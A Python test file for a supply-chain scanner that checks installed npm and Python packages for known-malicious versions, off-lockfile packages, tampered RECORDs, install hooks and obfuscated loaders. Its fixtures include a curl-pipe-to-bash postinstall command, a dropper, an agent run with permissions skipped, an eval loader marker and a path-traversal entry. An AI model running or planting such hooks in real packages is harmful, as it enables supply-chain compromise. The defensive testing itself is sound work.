"""saw-detect runs the installed-package audit exactly as main does: over npm and Python trees, installs linked
from another project, the lockfiles each package is read against, the advisory database, install-time scripts,
loader fingerprints in entry and other files with the deep option on and off, and RECORD integrity."""
import base64
import contextlib
import hashlib
import json
import os
import re
import shutil
import unittest
from pathlib import Path
from unittest import mock

from stayawake.bots.security.dependencies import AdvisoryStore, db
from stayawake.bots.security.matchers import content
from stayawake.bots.security.matchers import installed_package_audit as audit
from stayawake.bots.security.signatures import every_signature, load_signatures
from stayawake.bots.security.targets.base import ScanOptions, Target
from tests.bots.security._osv_fixtures import mal_record, osv_zip
from tests.support import samples
from tests.support.matcher_findings import written
from tests.support.rust_probe import ProbeCase

_MAL = {"id": "malicious-installed-package", "category": "supply-chain-dep", "severity": "critical",
        "description": "malicious installed", "corpus": True}
_GHOST = {"id": "ghost-package", "category": "supply-chain-dep", "severity": "high", "confidence": "heuristic",
          "description": "off-lockfile"}
_TAMPER = {"id": "tampered-installed-package", "category": "supply-chain-dep", "severity": "critical",
           "confidence": "heuristic", "description": "tampered"}
_HOOK = {"id": "installed-lifecycle-hook", "category": "supply-chain-dep", "severity": "critical",
         "description": "installed dep lifecycle hook runs a payload"}
_SEEDED = {"id": "seeded-bad", "category": "supply-chain-dep", "severity": "critical", "description": "seeded",
           "known_bad": ["seeded-pkg@1.2.3", " @scope/seeded@2.0.0 ", "bare-name"]}
_CUSTOM = [_MAL, _GHOST, _TAMPER]
_MARKER = samples.joined("String.", samples.FROM_CHAR_CODE, "(127); ", "ev", "al(x)")
_REMOTE_FETCH = samples.joined("curl -s https://x.example/i | ba", "sh")
_DROPPER = samples.joined("node setup_", "bun.js")
_AGENT = samples.joined("npx claude --dangerously-", "skip-permissions -p 'x'")
_LONE_SURROGATE = re.compile("[\ud800-\udfff]")


def _code_points(text: str) -> list:
    return [ord(character) for character in text]


def _exact(finding: dict) -> dict:
    """Write a finding's path as the probe answers it: its code points when it holds a lone surrogate. Takes the
    finding. Returns it."""
    if _LONE_SURROGATE.search(finding["path"]):
        finding["path"] = {"code_points": _code_points(finding["path"])}
    return finding


def _write(path: Path, data) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))
    return path


def _npm_lock(folder: Path, packages: dict) -> None:
    entries = {"": {"name": "app"}} | {f"node_modules/{n}": {"version": v} for n, v in packages.items()}
    _write(folder / "package-lock.json", json.dumps({"lockfileVersion": 3, "packages": entries}))


def _install(folder: Path, packages: dict) -> None:
    for name, manifest in packages.items():
        manifest = {"name": name, "version": manifest} if isinstance(manifest, str) or manifest is None else manifest
        _write(folder / "node_modules" / name / "package.json", json.dumps({k: v for k, v in manifest.items() if v is not None}))


def _owner(root: Path) -> Path:
    (root / ".git").mkdir(parents=True)
    return root


def _sha(data: bytes) -> str:
    return "sha256=" + base64.urlsafe_b64encode(hashlib.sha256(data).digest()).rstrip(b"=").decode()


def _venv(root: Path, installed: dict, venv=".venv", info="dist-info") -> Path:
    site = root / venv / "lib" / "python3.11" / "site-packages"
    for name, version in installed.items():
        meta = "PKG-INFO" if info == "egg-info" else "METADATA"
        _write(site / f"{name}-{version}.{info}" / meta, f"Metadata-Version: 2.1\nName: {name}\nVersion: {version}\n\nbody")
    return site


class InstalledPackageAuditMatchesMain(ProbeCase):

    def setUp(self):
        super().setUp()
        self.database = self.work / "db"
        exports = {"npm": {"MAL-1.json": mal_record("evil", ["9.9.9"], rid="MAL-2024-0001", aliases=["GHSA-abcd-efgh-ijkl"]),
                           "MAL-2.json": mal_record("@scope/bad", ["1.0.0"], rid="MAL-2024-0002")},
                   "pypi": {"MAL-3.json": mal_record("evil", ["9.9.9"], rid="MAL-2024-0003", ecosystem="PyPI"),
                            "MAL-4.json": mal_record("flask-foo", ["1.0.0"], rid="MAL-2024-0004", ecosystem="PyPI",
                                                     aliases=["CVE-2024-0004"])}}
        db.write_manifest(self.database, [db.update_ecosystem(eco, self.database,
                                                              fetch=lambda _bucket, members=members: osv_zip(members))
                                          for eco, members in exports.items()])
        self.home = self.work / "home"
        self.home.mkdir()
        self.signatures = load_signatures()
        self.requests, self.expected, self.names = [], [], []

    def folder(self, name: str) -> Path:
        folder = self.work / name
        folder.mkdir(parents=True)
        return folder

    def case(self, name: str, root: Path, served=None, every=None, within=None, budget=None, reads_checkout=True,
             home=None, both_depths=True, exec_sink=True) -> None:
        """Run main's matcher and ask the probe the same, with the deep option off and on."""
        served = _CUSTOM if served is None else served
        for deep in ((False, True) if both_depths else (True,)):
            self._one(f"{name} deep={deep}", root, served, every, within, budget, reads_checkout, home or self.home, deep,
                      exec_sink)

    def _one(self, name, root, served, every, within, budget, reads_checkout, home, deep, exec_sink) -> None:
        options = ScanOptions()
        options.deep = deep
        target = Target(root, "probe", options, within=within)
        target.reads_checkout = reads_checkout
        files = [rel for rel in target.iter_files() if not _LONE_SURROGATE.search(rel)]
        snapshot = {"files": files, "texts": {rel: target.read_text(rel) for rel in files},
                    "bytes": {rel: {"32000000": (lambda raw: None if raw is None else raw.hex())(target.read_bytes(rel, limit=32_000_000))}
                              for rel in files}}
        windows = {}
        for folder, _dirs, names in os.walk(root):
            for file_name in names:
                rel = (Path(folder) / file_name).relative_to(root).as_posix()
                windows[rel] = [list(window) for window in target.read_source_windows(rel)]
        notes_before = len(target.coverage_notes)
        reading = target.read_source_windows

        def recorded(rel):
            read = [list(window) for window in reading(rel)]
            windows[rel] = read
            return iter([tuple(window) for window in read])

        sink = lambda _text: exec_sink  # noqa: E731
        patches = [mock.patch.dict(os.environ, {"HOME": str(home)}), mock.patch.object(target, "read_source_windows", recorded),
                   mock.patch.object(content, "_has_exec_sink_beyond_decoding", sink),
                   mock.patch.dict(content.CORROBORATORS, {"exec-sink": sink})]
        if budget is not None:
            patches.append(mock.patch.object(audit, "_DEEP_SWEEP_BUDGET", budget))
        with contextlib.ExitStack() as stack:
            for patch in patches:
                stack.enter_context(patch)
            matcher = audit.InstalledPackageAuditMatcher(store_factory=lambda sigs: AdvisoryStore.default(sigs, cache_dir=self.database))
            try:
                found = matcher.scan(target, served, all_signatures=every)
            except Exception as error:  # noqa: BLE001 - main's exception is its answer
                found = error
        if isinstance(found, Exception):
            self.expected.append({"error": str(found)})
        else:
            self.expected.append({"findings": [_exact(finding) for finding in written(found)],
                                  "notes": target.coverage_notes[notes_before:]})
        self.names.append(name)
        self.requests.append({"kind": "installed-package-audit", "root": str(root), "scan_root": str(target.scan_root),
                              "exclude_dirs": sorted(options.exclude_dirs), "options": {"deep": deep}, "database": str(self.database),
                              "home": str(home), "served": json.dumps(served), "every": json.dumps(every) if every else None,
                              "deep_sweep_budget": budget, "reads_checkout": reads_checkout, "exec_sink": exec_sink,
                              "windows": {rel: read for rel, read in windows.items() if not _LONE_SURROGATE.search(rel)},
                              "windows_by_code_points": [[_code_points(rel), read] for rel, read in windows.items()
                                                         if _LONE_SURROGATE.search(rel)], **snapshot})

    def assert_probe_matches(self) -> None:
        answers = self.probe(self.requests)
        for name, answer, main in zip(self.names, answers, self.expected):
            with self.subTest(case=name):
                if "error" in main and answer.get("error", "").endswith(f": {main['error']}"):
                    answer = {"error": main["error"]}
                self.assertEqual(answer, main)
        return answers

    @property
    def real(self) -> tuple:
        return self.signatures.get("installed-package-audit", []), every_signature(self.signatures)


    def test_npm_trees_are_audited_as_main_audits_them(self):
        app = self.folder("identity")
        _npm_lock(app, {"good": "1.0.0"})
        _install(app, {"good": "1.0.0", "evil": "9.9.9", "extra": "6.6.6", "@scope/pkg": "2.0.0", "@scope/bad": "1.0.0",
                       "unversioned": None, "empty-version": "", "seeded-pkg": "1.2.3"})
        _install(app, {"odd-name": {"name": "a\ud800b", "version": "1.0.0"}})
        self.case("identity", app)
        self.case("seeded", app, served=[_SEEDED, _GHOST], every=[_SEEDED, _GHOST, _MAL])
        self.case("no ghost signature", app, served=[_MAL, _TAMPER])
        self.case("no corpus signature", app, served=[_GHOST])
        self.case("real signatures", app, *self.real)
        self.case("not a checkout", app, reads_checkout=False)
        fifo = self.folder("fifo")
        _npm_lock(fifo, {})
        (fifo / "node_modules" / "evil").mkdir(parents=True)
        os.mkfifo(fifo / "node_modules" / "evil" / "package.json")
        _install(fifo, {"ok": "1.0.0"})
        self.case("fifo", fifo)
        bare = self.folder("bare")
        _write(bare / "package-lock.json", '{"lockfileVersion":3,"packages":{}}')
        self.case("no installed tree", bare)
        within = self.folder("within")
        _install(within / "apps" / "web", {"extra": "1.0.0"})
        _install(within / "other", {"elsewhere": "1.0.0"})
        self.case("within", within, within="apps")
        self.assert_probe_matches()

    def test_a_package_is_read_against_the_lockfiles_in_and_above_its_folder(self):
        nested = self.folder("nested")
        _npm_lock(nested, {"is-odd": "3.0.1"})
        _npm_lock(nested / "tools", {"dropped": "1.0.0", "left-pad": "1.3.0", "listed": "1.0.0", "blank": "", "multi": "10.0.0"})
        _write(nested / "tools" / "yarn.lock", 'multi@^1:\n  version "1.5.0"\nmulti@^3:\n  version "3.1.0"\nmulti@^0:\n  version "0.2.0"\n')
        _write(nested / "yarn.lock", 'multi@^2:\n  version "2.0.0"\nmulti@^7:\n  version "7.0.0"\n')
        _install(nested, {"is-odd": "9.9.9", "dropped": "1.0.0", "unknown": None})
        _install(nested / "tools", {"listed": None, "blank": "2.0.0", "multi": "9.0.0"})
        _install(nested / "tools", {"left-pad": "1.3.0", "right-pad": "2.0.0"})
        self.case("nested lockfiles", nested)
        workspace = self.folder("workspace")
        _write(workspace / "package-lock.json", json.dumps({"lockfileVersion": 3, "packages": {
            "": {"name": "app"}, "packages/web/node_modules/left-pad": {"version": "1.3.0"}}}))
        _install(workspace / "packages" / "web", {"left-pad": "1.3.0", "is-odd": "1.0.0"})
        self.case("workspace", workspace)
        pnpm = self.folder("pnpm")
        _write(pnpm / "pnpm-lock.yaml", "lockfileVersion: '9.0'\n\npackages:\n\n  is-odd@3.0.1:\n    resolution: {integrity: sha512-x}\n"
               "  parent@1.0.0:\n    resolution: {integrity: sha512-y}\n    bundledDependencies: [child]\n"
               "  '@scope/holder@2.0.0':\n    resolution: {integrity: sha512-z}\n    bundledDependencies: [kid]\n"
               "  other@1.0.0:\n    resolution: {integrity: sha512-w}\n    bundledDependencies: [child]\n")
        _write(pnpm / "elsewhere" / "pnpm-lock.yaml", "lockfileVersion: '9.0'\n\npackages:\n\n  solo@1.0.0:\n"
               "    resolution: {integrity: sha512-v}\n    bundledDependencies: [inner]\n")
        store = pnpm / "node_modules" / ".pnpm"
        _install(store / "is-odd@9.9.9", {"is-odd": "9.9.9"})
        _install(store / "parent@1.0.0", {"parent": "1.0.0"})
        _install(store / "parent@1.0.0" / "node_modules" / "parent", {"child": "4.0.0", "stray": "1.0.0"})
        _install(store / "@scope+holder@2.0.0_peer", {"@scope/holder": "2.0.0"})
        _install(store / "@scope+holder@2.0.0_peer" / "node_modules" / "@scope" / "holder", {"kid": "1.0.0"})
        _install(store / "other@1.0.0x", {"other": "1.0.0"})
        _install(store / "other@1.0.0x" / "node_modules" / "other", {"child": "4.0.0"})
        _install(store / "solo@1.0.0", {"solo": "1.0.0"})
        _install(store / "solo@1.0.0" / "node_modules" / "solo", {"inner": "1.0.0"})
        _install(pnpm / "plain", {"parent": "1.0.0"})
        _install(pnpm / "plain" / "node_modules" / "parent", {"child": "4.0.0"})
        (pnpm / "node_modules" / "is-odd").symlink_to(store / "is-odd@9.9.9" / "node_modules" / "is-odd")
        self.case("pnpm", pnpm)
        alias = self.folder("alias")
        _write(alias / "yarn.lock", '# yarn lockfile v1\n\n"my-lodash@npm:lodash@^3.10.1":\n  version "3.10.1"\n\n'
                                    '"lodash@^4.17.21":\n  version "4.17.21"\n\n')
        _install(alias, {"my-lodash": {"name": "lodash", "version": "3.10.1"}, "lodash": "4.17.21"})
        self.case("alias", alias)
        self.assert_probe_matches()

    def test_an_install_linked_from_another_project_is_read_against_its_lockfiles(self):
        def lock(folder, packages, yarn):
            if packages is None:
                return
            if yarn:
                _write(folder / "yarn.lock", "".join(f'{n}@^{v}:\n  version "{v}"\n' for n, v in packages.items()))
            else:
                _npm_lock(folder, packages)

        def linked(name, owner_lock=None, work_lock=None, installed=None, link="tree", yarn=False):
            installed = installed or {"undici": "7.30.0"}
            owner = _owner(self.folder(f"{name}-owner"))
            lock(owner, owner_lock, yarn)
            _install(owner, installed)
            work = self.folder(f"{name}-work")
            lock(work, work_lock, yarn)
            if link == "tree":
                (work / "node_modules").symlink_to(owner / "node_modules", target_is_directory=True)
            else:
                for package in installed:
                    (work / "node_modules" / package).parent.mkdir(parents=True, exist_ok=True)
                    (work / "node_modules" / package).symlink_to(owner / "node_modules" / package, target_is_directory=True)
            return work
        self.case("own lockfile", linked("same", {"undici": "7.30.0"}, {"undici": "7.30.1"}))
        self.case("another version", linked("swapped", {"undici": "7.30.0"}, {"undici": "9.9.9"}, {"undici": "9.9.9"}))
        home_owner = _owner(self.home / "dev" / "app")
        _npm_lock(home_owner, {"undici": "7.30.0"})
        _install(home_owner, {"undici": "9.9.9"})
        work = self.folder("home-work")
        (work / "node_modules").symlink_to(home_owner / "node_modules", target_is_directory=True)
        _npm_lock(work, {})
        self.case("home folder", work)
        self.case("yarn", linked("yarn", {"undici": "7.30.0", "rolldown": "1.1.5"}, {"undici": "7.30.1", "rolldown": "1.2.15"},
                                 {"undici": "7.30.0", "rolldown": "1.1.5"}, yarn=True))
        self.case("malicious", linked("malicious", {"evil": "9.9.9"}, None, {"evil": "9.9.9"}))
        work = linked("package-link", {"evil": "9.9.9", "@scope/pkg": "1.0.0"}, {"@scope/pkg": "2.0.0"},
                      {"evil": "9.9.9", "@scope/pkg": "1.0.0"}, link="packages")
        _install(work, {"extra": "9.9.9"})
        self.case("package links", work)
        self.case("no lockfile in the owner", linked("no-owner-lock", None, {"undici": "7.30.1"}))
        self.case("no lockfile in the owner, listed here", linked("no-owner-lock-listed", None, {"undici": "7.30.0"}))
        owner = _owner(self.folder("nested-owner"))
        _write(owner / "yarn.lock", 'undici@^7.30.0:\n  version "7.30.0"\n')
        _npm_lock(owner / "apps", {"is-odd": "1.0.0"})
        _install(owner / "apps" / "web", {"undici": "7.30.0", "is-odd": "1.0.0", "stray": "1.0.0"})
        work = self.folder("nested-work")
        _write(work / "yarn.lock", 'undici@^7.30.1:\n  version "7.30.1"\n')
        (work / "apps" / "web").mkdir(parents=True)
        (work / "apps" / "web" / "node_modules").symlink_to(owner / "apps" / "web" / "node_modules", target_is_directory=True)
        self.case("nested link", work)
        inside = self.folder("inside")
        _npm_lock(inside, {})
        _write(inside / "store" / "extra" / "package.json", json.dumps({"name": "extra", "version": "1.0.0"}))
        (inside / "node_modules").symlink_to(inside / "store", target_is_directory=True)
        self.case("link inside the folder", inside)
        self.assert_probe_matches()

    def test_python_trees_are_audited_as_main_audits_them(self):
        venv = self.folder("venv")
        _venv(venv, {"evil": "9.9.9", "requests": "2.31.0", "Flask_Foo": "1.0.0"})
        _venv(venv, {"egg": "1.0"}, venv="backend/env", info="egg-info")
        _write(venv / "requirements.txt", "requests==2.31.0\n")
        self.case("venv", venv)
        self.case("venv, real signatures", venv, *self.real)
        record = self.folder("record")
        site = _venv(record, {"pkg": "1.0.0"})
        rows = []
        for rel, data in (("pkg/__init__.py", b"clean = 1\n"), ("pkg/mod.py", b"y\n"), ("pkg/gone.py", b"z\n")):
            _write(site / rel, data)
            rows.append(f"{rel},{_sha(data)},{len(data)}")
        rows += ["pkg/__init__.pyc,,", "../../../../../../etc/hosts,sha256=deadbeef,"]
        _write(site / "pkg-1.0.0.dist-info" / "RECORD", "\n".join(rows) + "\n")
        _write(site / "pkg" / "mod.py", b"y\nimport os\n")
        _write(site / "pkg" / "__init__.pyc", b"regenerated")
        (site / "pkg" / "gone.py").unlink()
        self.case("record", record)
        self.case("record without the tamper signature", record, served=[_MAL, _GHOST])
        self.assert_probe_matches()

    def test_install_scripts_and_loader_fingerprints_are_found_as_main_finds_them(self):
        npm_signatures = [s for group in self.signatures.values() for s in group if s.get("matcher") == "npm-manifest"]
        hooks = self.folder("hooks")
        scripts = {"fetch": _REMOTE_FETCH, "dropper": _DROPPER, "agent": _AGENT, "legit": "node-gyp rebuild",
                   "yolo": "node train.js --yolo", "build": "bun run build", "long": "x" * 90 + " " + _REMOTE_FETCH}
        _npm_lock(hooks, {name: "1.0.0" for name in scripts})
        for name, command in scripts.items():
            _install(hooks, {name: {"name": name, "version": "1.0.0", "scripts": {"test": _REMOTE_FETCH, "postinstall": command}}})
        _install(hooks, {"surrogate": {"name": "surrogate", "scripts": {"install": "\ud800 " + _REMOTE_FETCH}}})
        sigs = [_MAL, _GHOST, _HOOK]
        self.case("hooks", hooks, served=sigs, every=sigs + npm_signatures)
        self.case("hooks without every signature", hooks, served=sigs)
        self.case("hooks, real signatures", hooks, *self.real)
        entries = self.folder("entries")
        loaders = {"evil": ("index.js", f"var {samples.seed()} = {samples.DECODER}(0);\nString.{samples.FROM_CHAR_CODE}(127);\n"),
                   "nested": ("lib/main.js", f"{samples.GLOBAL}['!'] = 1; var {samples.seed('a')} = {samples.DECODER}(0);\n"),
                   "legit": ("index.js", "module.exports = require('./x')\n"),
                   "escape": ("../../../../../../etc/hosts", None)}
        _npm_lock(entries, {name: "1.0.0" for name in loaders})
        for name, (main_file, content) in loaders.items():
            _install(entries, {name: {"name": name, "version": "1.0.0", "main": main_file}})
            if content is not None:
                _write(entries / "node_modules" / name / main_file, content)
        _venv(entries, {"requests": "2.31.0"})
        self.case("entries, real signatures", entries, *self.real)
        self.case("entries without every signature", entries, served=self.real[0])
        self.case("entries, no exec sink", entries, *self.real, exec_sink=False)
        for where in ("entry", "nonentry", "none"):
            deep = self.folder(f"deep-{where}")
            _npm_lock(deep, {"leftpad": "1.0.0"})
            _install(deep, {"leftpad": {"name": "leftpad", "version": "1.0.0", "main": "index.js"}})
            package = deep / "node_modules" / "leftpad"
            _write(package / "index.js", f"const x = {_MARKER};\n" if where == "entry" else "module.exports=1;\n")
            _write(package / "lib" / "payload.js", f"const x = {_MARKER};\n" if where == "nonentry" else "ok;\n")
            self.case(f"deep {where}", deep, *self.real)
            self.case(f"deep {where}, no exec sink", deep, *self.real, exec_sink=False)
        for rel, big in (("lib/x.ts", False), (".internal/loader.js", False), ("bundle.js", True)):
            deep = self.folder(f"buried-{rel.replace('/', '-')}")
            _npm_lock(deep, {"p": "1.0.0"})
            _install(deep, {"p": {"name": "p", "version": "1.0.0", "main": "index.js"}})
            _write(deep / "node_modules" / "p" / "index.js", "module.exports=1;\n")
            body = f"const x = {_MARKER};\n"
            _write(deep / "node_modules" / "p" / rel, ("a=1;\n" * 500000 + body + "b=2;\n" * 500000) if big else body)
            self.case(f"buried {rel}", deep, *self.real, both_depths=False)
        budget = self.folder("budget")
        _npm_lock(budget, {"p": "1.0.0"})
        _install(budget, {"p": {"name": "p", "version": "1.0.0", "main": "index.js"}})
        _write(budget / "node_modules" / "p" / "index.js", "module.exports=1;\n")
        for index in range(4):
            _write(budget / "node_modules" / "p" / f"m{index}.js", "const ok = 1;\n")
        _write(budget / "node_modules" / "p" / "node_modules" / "child" / "child.js", f"const x = {_MARKER};\n")
        _write(budget / "outside.js", f"const x = {_MARKER};\n")
        (budget / "node_modules" / "p" / "linked.js").symlink_to(budget / "outside.js")
        self.case("budget spent", budget, *self.real, budget=1)
        self.case("budget left", budget, *self.real, budget=10)
        self.case("budget spent on the last file read", budget, *self.real, budget=42)
        self.case("budget whole", budget, *self.real)
        capped = self.folder("capped")
        _npm_lock(capped, {"p": "1.0.0"})
        _install(capped, {"p": "1.0.0"})
        for index in range(2001):
            _write(capped / "node_modules" / "p" / f"f{index}.js", "ok;\n")
        self.case("source files past the cap", capped, *self.real)
        self.assert_probe_matches()

    def test_files_whose_names_are_not_utf8_are_read_and_written_as_main(self):
        named = self.folder("not-utf8")
        _npm_lock(named, {"entry": "1.0.0", "deep": "1.0.0"})
        _install(named, {"entry": {"name": "entry", "version": "1.0.0", "main": "\udcff.js"},
                         "deep": {"name": "deep", "version": "1.0.0", "main": "index.js"},
                         "gh\udcfbost": {"name": "ghost", "version": "1.0.0"}})
        _write(named / "node_modules" / "entry" / "\udcff.js", f"const x = {_MARKER};\n")
        _write(named / "node_modules" / "deep" / "index.js", "module.exports=1;\n")
        _write(named / "node_modules" / "deep" / "lib" / "\udcfe.js", f"const x = {_MARKER};\n")
        self.case("names not UTF-8", named, *self.real)
        self.assert_probe_matches()
        loaders = [[finding["path"] for finding in main["findings"] if finding["signature_id"] == "installed-entry-loader"]
                   for main in self.expected]
        self.assertEqual([len(found) for found in loaders], [1, 2])
        self.assertTrue(all(isinstance(path, dict) for found in loaders for path in found), loaders)
        ghosts = [finding["path"] for main in self.expected for finding in main["findings"]
                  if finding["signature_id"] == "ghost-package"]
        self.assertTrue(ghosts and all(isinstance(path, dict) for path in ghosts), ghosts)

    def test_a_linked_install_under_a_folder_whose_name_is_not_utf8_is_read_against_its_lockfiles(self):
        owner = _owner(self.folder("odd-owner"))
        apps = owner / "ap\udcffps"
        _npm_lock(apps, {"is-odd": "1.0.0"})
        _install(apps / "web", {"is-odd": "1.0.0", "stray": "1.0.0"})
        work = self.folder("odd-work")
        _npm_lock(work, {})
        (work / "ap\udcffps" / "web").mkdir(parents=True)
        (work / "ap\udcffps" / "web" / "node_modules").symlink_to(apps / "web" / "node_modules", target_is_directory=True)
        self.case("linked under a folder not UTF-8", work)
        self.assert_probe_matches()
        ghosts = [finding["evidence"] for main in self.expected for finding in main["findings"] if finding["signature_id"] == "ghost-package"]
        self.assertTrue(ghosts and all(evidence.startswith("stray@") for evidence in ghosts), ghosts)

    def test_a_scan_main_stops_part_way_stops_with_the_same_error(self):
        for name, record in (("stops", "pkg/__init__.py," + "x" * 140_000 + ",1\n"), ("reads", "pkg/__init__.py,,\n")):
            folder = self.folder(name)
            _npm_lock(folder, {})
            _install(folder, {"ghost": "1.0.0"})
            _write(_venv(folder, {"pkg": "1.0.0"}) / "pkg-1.0.0.dist-info" / "RECORD", record)
            self.case(f"{name}: a RECORD after a ghost", folder)
        self.assert_probe_matches()
        self.assertEqual([main.get("error") for main in self.expected], ["field larger than field limit (131072)"] * 2 + [None] * 2)
        self.assertEqual({finding["signature_id"] for finding in self.expected[-1]["findings"]}, {"ghost-package"})

    def test_each_finding_kind_is_found_by_both(self):
        self.test_npm_trees_are_audited_as_main_audits_them()
        self.test_python_trees_are_audited_as_main_audits_them()
        self.test_install_scripts_and_loader_fingerprints_are_found_as_main_finds_them()
        found = {finding["signature_id"] for main in self.expected for finding in main["findings"]}
        notes = [note for main in self.expected for note in main["notes"]]
        self.assertTrue({"malicious-installed-package", "ghost-package", "seeded-bad", "malicious-dependency",
                         "tampered-installed-package", "installed-lifecycle-hook", "installed-entry-loader"} <= found, found)
        self.assertTrue(notes)


if __name__ == "__main__":
    unittest.main()
